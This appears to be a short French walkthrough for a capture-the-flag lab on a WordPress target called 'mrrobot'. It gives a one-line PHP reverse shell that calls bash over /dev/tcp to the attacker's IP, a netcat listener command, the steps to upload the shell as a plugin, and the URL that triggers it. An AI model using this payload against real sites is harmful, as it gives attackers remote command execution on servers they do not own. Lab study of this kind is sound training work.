Utiliser ifconfig pour trouver votre IP.
Créer un reverseshell php basique qui utilise nc.
Lui donner comme nom : reverseshell_VOTRENOM.php
Prenez un port autre que 4444.
````
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.1.18/4444 0>&1'"); ?>
````
Mettre un nc en écoute sur votre kali.
````
nc -lvp 4444
````
Aller sur l'onglet Plugins, [Add new],[Upload plugin], [brows], [Install now]   
Aller sur l'onglet Media, trouvez votre shell... Cliquez dessus et trouvez son url:
Lancez le
````
http://mrrobot/wp-content/uploads/date/webshell_VOTRENOM.php?cmd=id
````

Vous avez votre shell dans le nc. Faites un pwd.

Le flag est le nom du logiciel qui a servi à installer wordpress: /opt/XXXXx/apps/wordpress/...
